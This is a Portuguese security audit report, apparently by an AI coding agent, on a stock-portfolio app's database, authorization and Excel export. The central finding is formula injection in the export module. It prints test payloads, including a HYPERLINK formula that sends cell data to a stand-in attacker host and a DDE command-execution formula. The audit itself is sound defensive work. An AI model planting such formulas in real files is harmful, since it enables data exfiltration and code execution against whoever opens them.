# Auditoria — Carteira Recomendada / Usuários / Sistema / Exportação Excel (refresh 2026-12-10)

**Missão:** auditoria pura, zero mudança de código de produto. Escopo: `data/carteira_recomendada.py`,
`data/admin_usuarios.py`, `ui/usuarios_tab.py`, `jobs/export_excel.py`, `scripts/aplicar_migracao_sql.py`,
`sql/carteira_recomendada.sql`. Única ação fora de "zero mudança" nesta auditoria: `pip install
openpyxl>=3.1` no venv compartilhado (`~/Projects/pregao/.venv`) — não é mudança de código (nada no
repositório git muda), é só sincronizar o ambiente com a dependência que **já está declarada** em
`requirements.txt:66` desde a Fase 5, e que estava ausente deste venv específico (ver achado #4). Sem
isso, não seria possível nem importar `jobs/export_excel.py`, nem rodar `tests/test_export_excel.py`, nem
testar a questão central da missão (injeção de fórmula).

**Como este documento foi feito:** leitura completa dos 6 arquivos do escopo + `sql/carteira_recomendada.sql`
(histórico completo de comentários), consulta de leitura REAL ao Supabase de produção (cliente real via
`data/supabase_client.obter_cliente()`, credencial de `.streamlit/secrets.toml` deste worktree) nas 3
tabelas da Carteira Recomendada, execução real (rede real via yfinance) comparando o resultado paralelo
(`ThreadPoolExecutor`, PR #424) contra sequencial para 4 tickers reais, execução real do pipeline de
exportação Excel (`_preencher_resumo_executivo`/`_preencher_research`, as mesmas funções de produção) com
payload de injeção de fórmula, execução real de `data/admin_usuarios.py` com um cliente Supabase
"armadilha" (levanta exceção se qualquer método for chamado) para confirmar que e-mail não-admin nunca
toca o banco, e execução da suíte de testes pertinente. Nenhuma escrita/alteração foi feita em nenhum
dado real do Supabase — todas as consultas foram `select`.

---

## Resposta à pergunta crítica da missão — RESOLVIDA, não é mais um achado aberto

**Pergunta:** as 3 tabelas de `sql/carteira_recomendada.sql` (`carteira_recomendada_itens`,
`_historico`, `_acompanhamento`) existem HOJE em produção, com dados reais?

**Resposta confirmada por consulta real ao Supabase de produção (2026-12-10, leitura via
`cliente.table(...).select("*", count="exact")`):**

| Tabela | Existe? | Linhas | Amostra real |
|---|---|---|---|
| `carteira_recomendada_itens` | **SIM** | **4** | RDOR3, PETR4, VIVA3, ALPA4 — `atualizado_em: 2026-12-10T11:35:08Z` (atualizada hoje) |
| `carteira_recomendada_historico` | **SIM** | **146** | primeiro registro `2026-11-17`, eventos `entrada_na_carteira`/`preco_alvo` |
| `carteira_recomendada_acompanhamento` | **SIM** | **105** | primeiro registro `2026-11-17`, `retorno_pct` calculado por ticker/data |

**As 3 tabelas existem e têm dados reais, persistidos e atualizados até hoje.** O achado de 2026-11-13
("tabelas nunca criadas, `PGRST205`, tudo degrada pra `None`/`False`") está **documentado no próprio
`sql/carteira_recomendada.sql:84-97` como um estado histórico, já superado**: o mesmo arquivo registra, nas
linhas 99-110, que a migration foi **aplicada em produção em 2026-11-14** com aprovação explícita do
Rodrigo, e confirma (linhas 159-162, auditoria de 2026-11-23) uma consulta real já tendo visto 4 linhas
nessa época. Esta auditoria **reconfirma com dado fresco de hoje** que o estado "aplicada e funcionando"
continua verdadeiro um mês depois — a Carteira Recomendada tem histórico real, acompanhamento real de
desempenho recomendado×realizado, e a tabela "snapshot vigente" não é mais uma promessa vazia.

**Consequência direta para a pista #1 da missão (PR #391):** como as tabelas existem e têm dado real, o
delete filtrado de `salvar_carteira()` (`data/carteira_recomendada.py:632-644`,
`.delete().in_("ticker", tickers_saida)`) **não é um fix de código morto** — é uma correção que executa de
verdade a cada rodada do job noturno, contra uma tabela com 4 linhas vivas hoje. Lido o código: o loop de
upsert (linhas 613-627) é seguido por um bloco que lê `tickers_persistidos` da própria tabela, calcula
`tickers_saida = tickers_persistidos - tickers_novos` e só então deleta, **sempre filtrado pela lista
explícita** (nunca `.delete()` sem filtro) — coerente com a regra do projeto. Falha no delete é só logada
(try/except próprio, linhas 639-644); os itens novos já foram salvos antes, então uma falha de delete nunca
corrompe o save. Avaliação: **correto, sem achado novo.**

---

## Resumo executivo (achados por severidade)

| # | Achado | Severidade | Onde |
|---|---|---|---|
| 1 | `jobs/export_excel.py` escreve texto de origem externa (resumo de IA do Comitê, nome/recomendação/link de casas de research) direto em célula, sem nenhuma sanitização contra injeção de fórmula Excel — confirmado com payload real: a célula sai do pipeline de produção marcada como FÓRMULA (`data_type='f'`), que o Excel executa ao abrir (`fullCalcOnLoad=True` setado pelo próprio módulo) | **ALTO** | `jobs/export_excel.py:477,707-719,730,736` |
| 2 | Ambiente de desenvolvimento compartilhado (`~/Projects/pregao/.venv`) estava sem `openpyxl` instalado, embora declarado em `requirements.txt:66` desde a Fase 5 (2026-12-03/04) — qualquer `pytest tests/` (sem filtro) ou `import jobs.export_excel` falharia neste venv até alguém sincronizar | **MÉDIO** (dev, não produção — Streamlit Cloud reinstala `requirements.txt` do zero a cada deploy) | venv compartilhado, `requirements.txt:66` |
| 3 | PR #424 (liquidez em paralelo via `ThreadPoolExecutor`) — **sem achado**, confirmado correto com rede real | — | `data/carteira_recomendada.py:485-492` |
| 4 | PR #391 (delete filtrado de tickers que saíram) — **sem achado**, confirmado correto e agora executando de verdade contra dado real (ver seção da pergunta crítica) | — | `data/carteira_recomendada.py:632-644` |
| 5 | `data/admin_usuarios.py` — **sem achado**, reconfirmado que e-mail não-admin nunca toca o Supabase, nem indiretamente | — | `data/admin_usuarios.py:18-21,34-38,94-99` |

---

## 1. `jobs/export_excel.py` — injeção de fórmula Excel/CSV (OWASP), ALTO

### 1.1 Mecanismo confirmado com teste real contra o código de produção

`openpyxl` (3.1.5, a mesma versão do projeto) classifica **automaticamente** qualquer string atribuída a
uma célula que comece com `=` como fórmula (`cell.data_type == "f"`) — não existe isso ser uma decisão do
código do projeto, é o comportamento padrão da biblioteca ao fazer `celula.value = texto`. Confirmado por
execução direta:

```
ws['A1'] = '=1+1'                                        -> data_type = 'f'
ws['A2'] = '=HYPERLINK("http://evil.example","clique")'   -> data_type = 'f'
ws['A3'] = '+1+1'   / '-1+1'  / '@SUM(1,1)'                -> data_type = 's' (string literal, não formula)
```

(`+`, `-`, `@` iniciais — o trio clássico do OWASP CSV Injection — **não** acionam esse comportamento em
`.xlsx` nativo porque a célula tem tipo explícito no XML; o vetor real aqui é especificamente `=`.)

Em seguida, chamei as **funções de produção** `_preencher_resumo_executivo` e `_preencher_research`
(`jobs/export_excel.py`) com um `consolidado`/`relatorio` fabricado contendo payload de injeção nos campos
que o módulo preenche sem nenhuma sanitização, salvei o workbook de verdade e reabri com
`openpyxl.load_workbook`:

| Campo | Payload | Local no código | Resultado real |
|---|---|---|---|
| `consolidado["resumo_executivo"]` | `=HYPERLINK("http://attacker.example/exfil?x="&A1,"Ver detalhes")` | `jobs/export_excel.py:477` | **`data_type='f'`** — fórmula viva |
| `tabela_comparativa[0]["casa"]` | `=cmd\|"/c calc"!A1` (DDE clássico) | `jobs/export_excel.py:707-716` | **`data_type='f'`** — fórmula viva |
| `tabela_comparativa[0]["recomendacao_original"]` | `+SOMA(A1:A10)` | idem | `data_type='s'` (safe só porque `+` não é auto-detectado pelo openpyxl; ver nota abaixo) |
| `tabela_comparativa[0]["link"]` | `-2+2` | idem | `data_type='s'` (mesmo motivo) |

**Conclusão real, não hipotética:** se `resumo_executivo` (resumo gerado pelo Comitê de Especialistas,
`data/coordenador_central/consolidacao.py:consolidar`) ou o nome/texto de uma casa de research
(`data/research/comparador.py`, dado extraído de publicação/documento real de terceiro) começar com `=`,
o arquivo `.xlsx` exportado abre no Excel com uma fórmula **executável** nessa célula — e o próprio módulo
seta `wb.calculation = CalcProperties(fullCalcOnLoad=True)` (`jobs/export_excel.py:436`), o que **garante**
recálculo automático ao abrir (reforça o impacto, não é um detalhe neutro). Em Google Sheets (mencionado
explicitamente no pedido da missão), uma fórmula como `=IMPORTXML(...)`/`=IMPORTDATA(...)` dispara sem
exigir clique nenhum.

### 1.2 Por que isso é um achado real, não um "e se"

- **Zero sanitização em todo o módulo**: busquei por `segura`/`sanitiz`/`lstrip` em `jobs/export_excel.py`
  (1204 linhas) — nenhuma ocorrência. Nenhuma das ~15 chamadas de `_rotulo_valor`/`ws.cell(value=...)` que
  recebem texto de `consolidado`/`relatorio_research` (dado vindo de IA/documento externo) passa por
  qualquer verificação de prefixo antes de `celula.value = valor`.
- **O projeto já tem o padrão certo, só não foi reaplicado aqui**: `ui/usuarios_tab.py` tem
  `_celula_segura_csv`, que prefixa com `'` qualquer célula que comece com `=`/`+`/`-`/`@` antes de exportar
  CSV — confirmado como "implementação correta e testada" na auditoria de 2026-12-01
  (`docs/auditoria-carteira-usuarios-sistema-20261201.md`, seção 2). `jobs/export_excel.py` é um módulo
  **posterior** (Fase 5, 2026-12-03/04) que lida com uma superfície de dado externo pelo menos tão sensível
  (resumo de IA + texto de research de terceiros) e não reaproveitou esse padrão.
- **Mitigação incidental, não intencional, em 2 de ~6 campos de texto**: `pontos_atencao` (tanto do Resumo
  Executivo, `jobs/export_excel.py:515`, quanto de Research das Casas, linha ~748) escreve
  `value=f"• {texto}"` — o prefixo de bullet "• " acaba neutralizando um `=` inicial **por acaso** (o
  caractere que o openpyxl examina já não é mais o primeiro), não por um guard deliberado. Os demais campos
  (`resumo_executivo`, `casa`, `recomendacao_original`, `link`, `dispersao.resumo`,
  `consenso.categoria_mais_comum`, `data_publicacao`, `tipo_documento`) não têm esse acaso a favor.
- **Zero cobertura de teste**: `tests/test_export_excel.py` (19 testes, todos passando) não tem nenhum teste
  de injeção de fórmula — busquei por `injec`/`HYPERLINK`/`data_type`/`=1+1`: zero ocorrências.

### 1.3 Severidade e por que não é CRÍTICO

Classifiquei **ALTO**, não CRÍTICO, por duas razões que limitam o impacto prático (mas não o tornam
desprezível):

1. **Exige comprometimento upstream, não é um campo digitado livremente pelo Rodrigo.** O vetor realista é
   (a) o resumo gerado pelo Comitê (LLM) ecoando um trecho malicioso de uma notícia/documento que ele leu,
   ou (b) um documento real de uma casa de research (ou um nome de casa) carregando esse prefixo — nenhum
   dos dois é um campo de formulário que um atacante externo controla diretamente hoje.
2. **Excel moderno tem camadas de proteção que reduzem (não eliminam) o risco de execução de código**:
   DDE legado (`=cmd|...`) está desabilitado por padrão desde atualizações de segurança de 2017+; arquivos
   baixados da internet costumam abrir em "Modo de Exibição Protegido", exigindo um clique de "Habilitar
   Edição" antes de qualquer fórmula calcular. O risco real remanescente é **phishing/exfiltração via
   `HYPERLINK`/`WEBSERVICE`** e, no Google Sheets, fórmulas de importação que rodam sem esse atrito.

Ainda assim, é um achado real e concreto: a mitigação já existe e já está testada em outro lugar do mesmo
projeto, e simplesmente não chegou a este módulo.

### 1.4 O que ficaria pronto pra corrigir (não implementado — zero código nesta auditoria)

Uma função equivalente a `_celula_segura_excel(valor)` — mesma lógica de `_celula_segura_csv`
(`ui/usuarios_tab.py`), prefixando com `'` qualquer string que comece com `=`/`+`/`-`/`@` — aplicada em
`_rotulo_valor` e no laço de `_preencher_research` **antes** de `celula.value = valor`, só nos campos de
texto que vêm de fonte externa (resumo do Comitê, tabela de research) — nunca nos rótulos/labels fixos do
próprio código, nem nas células de fórmula nativa de DCF (essas já são fórmula intencional, construída só
com referências de célula e números do próprio Python, nunca com texto externo).

---

## 2. `data/carteira_recomendada.py` — PR #424 (liquidez em paralelo), sem achado

Testei o padrão exato usado em `montar_carteira_recomendada` (`ThreadPoolExecutor` + `dict(zip(tickers,
executor.map(...)))`, linhas 485-492) de duas formas:

1. **Teste sintético com atraso proposital invertido** (o ticker que demora mais é o primeiro da lista, pra
   forçar término fora de ordem): 5 tickers fake, delay decrescente de 0.5s a 0.05s — todos os 5 resultados
   bateram com o valor esperado do próprio ticker, nenhum embaralhado entre tickers.
2. **Teste com rede real** (`data/prices.obter_cotacao` via yfinance, 4 tickers reais — PETR4, VALE3, ITUB4,
   RDOR3): comparei o volume devolvido pela via paralela (código exato do PR #424) contra uma chamada
   sequencial 1-a-1 para os mesmos tickers — **os 4 valores bateram exatamente** (ex.: PETR4 3.111.900 em
   ambos).

`executor.map` preserva a ordem do iterável de entrada independente da ordem real de término de cada
thread — por isso `dict(zip(tickers_selecionados, executor.map(...)))` nunca embaralha liquidez entre
tickers. **Confirmado correto, sem achado.**

---

## 3. `data/admin_usuarios.py` — reconfirmação de autorização, sem achado

Repeti a validação com um cliente Supabase "armadilha" (`__getattr__` levanta `AssertionError` em qualquer
uso) passado deliberadamente para `obter_usuarios_admin`/`diagnosticar_usuarios_admin` com um e-mail
fabricado fora da lista de admins:

```
obter_usuarios_admin("atacante.nao.admin@example.com", cliente=<armadilha>) -> None
diagnosticar_usuarios_admin(...) -> {'ok': False, 'etapa': 'NAO_ADMIN', ...}
obter_usuarios_admin("", cliente=<armadilha>) -> None
```

Nenhuma chamada lançou `AssertionError` — ou seja, `_admin_autorizado()` (linhas 18-21) rejeita **antes**
de qualquer `.table()`/`.select()` tocar o cliente, mesmo passando o cliente explicitamente por parâmetro
(não só pelo `obter_cliente()` default). Mesma conclusão da auditoria de 2026-12-01, reconfirmada com um
e-mail fake real e um cliente que provaria o contrário se a ordem das checagens tivesse mudado.

---

## 4. Ambiente — `openpyxl` ausente do venv compartilhado, MÉDIO (dev, não produção)

Antes de qualquer teste real desta auditoria, `"C:/Users/Dell/Projects/pregao/.venv/Scripts/python.exe" -m
pip show openpyxl` devolveu "Package(s) not found" — apesar de `requirements.txt:66` declarar
`openpyxl>=3.1` desde a Fase 5 (2026-12-03/04, a própria auditoria de viabilidade já tinha alertado sobre
esse risco de dessincronia, citando o precedente real do `selectolax`/`googlenewsdecoder`). Consequência
real: `tests/test_export_excel.py` faz `import openpyxl` sem guard — rodar `pytest tests/` (sem filtro) ou
`python -m jobs.export_excel` neste venv, antes desta auditoria, falharia na coleta/importação. Instalei
`openpyxl==3.1.5` (a mesma versão pinada) neste venv compartilhado para viabilizar os testes reais pedidos
pela missão — **não é mudança de código** (zero diff no git), é sincronizar o ambiente com uma dependência
já committada. Isso não afeta produção (Streamlit Community Cloud reinstala `requirements.txt` do zero a
cada deploy, então já teria `openpyxl` lá), mas é uma lacuna real de setup local que bloquearia qualquer
outra sessão/worktree que compartilhe este mesmo venv até alguém rodar `pip install -r requirements.txt`.

---

## 5. Validação executada

```
C:/Users/Dell/Projects/pregao/.venv/Scripts/python.exe -m pytest -q tests/ -k "carteira or usuarios or export_excel or admin"
```
→ **211 passed**, zero falha, zero skip (inclui os 19 testes de `tests/test_export_excel.py`, que só
puderam coletar depois de instalar `openpyxl` — ver seção 4).

Além disso:
- Consulta real de leitura ao Supabase de produção nas 3 tabelas de `sql/carteira_recomendada.sql`
  (contagem + amostra, ver seção da pergunta crítica).
- Teste real de injeção de fórmula contra `_preencher_resumo_executivo`/`_preencher_research` (funções de
  produção, não um mock) com payload controlado, confirmando `data_type='f'` na célula resultante.
- Teste real (rede yfinance) comparando liquidez paralela (PR #424) contra sequencial pra 4 tickers reais.
- Teste real de `data/admin_usuarios.py` com cliente Supabase "armadilha" pra confirmar que não-admin nunca
  toca o banco.

**Não validado (declarado explicitamente, regra 6 do CLAUDE.md):**
- Não abri o `.xlsx` gerado dentro de um Excel/Google Sheets de verdade (navegador/desktop) — a confirmação
  de `data_type='f'` via `openpyxl.load_workbook` é a mesma forma como o Excel identifica uma célula como
  fórmula no XML (`<f>`), mas não presenciei visualmente o recálculo/exploração acontecendo numa sessão real
  de Excel/Sheets.
- Não testei o caminho completo `ui/visao_360_tab.py:_render_exportar_excel` → clique no botão → download
  no navegador (só as funções de `jobs/export_excel.py` diretamente) — não foi necessário pra responder a
  pergunta de injeção de fórmula, que é sobre o conteúdo da célula no arquivo gerado, não sobre o clique.
- Não investiguei se `consolidado["resumo_executivo"]`/`casa`/`recomendacao_original` já tiveram, na prática,
  algum valor real começando com `=`/`+`/`-`/`@` (não há indício disso nos 4 itens reais vistos na Carteira
  Recomendada hoje) — o achado é sobre a ausência do mecanismo de defesa, não sobre uma exploração já
  ocorrida.
- Não medi o tempo total de `montar_carteira_recomendada` com paralelismo real de ponta a ponta (só a parte
  de liquidez, que é a mudança do PR #424) — fora do escopo da pergunta específica da missão.

---

## Referências

- `sql/carteira_recomendada.sql:84-198` — histórico completo (proposta → aplicada 2026-11-14 → migration
  adicional ainda proposta de `sinal_comite`/`confianca_comite`/`score_comite`, não aplicada).
- `docs/auditoria-carteira-usuarios-sistema-20261201.md` — achado original do delete nunca filtrado (item 1,
  seção 3.3), corrigido pela PR #391 e reconfirmado nesta auditoria como executando de verdade.
- `docs/auditoria-exportacao-excel-viabilidade-20261203.md` — já havia alertado sobre o risco de
  dessincronia do `openpyxl` (seção 2) e sobre superfície de ataque de arquivo na importação futura (seção
  4); não tinha avaliado a direção de exportação por injeção de fórmula, que é o achado novo desta auditoria.
- PR #391 (`fix(carteira): remove tickers que saíram da carteira recomendada ao salvar`, commit `34c5326`).
- PR #424 (`perf(earnings,mercado,carteira): corrige 3 causas reais medidas de navegação pesada`, commit
  `aa4db4f`, mergeada hoje 2026-12-10).
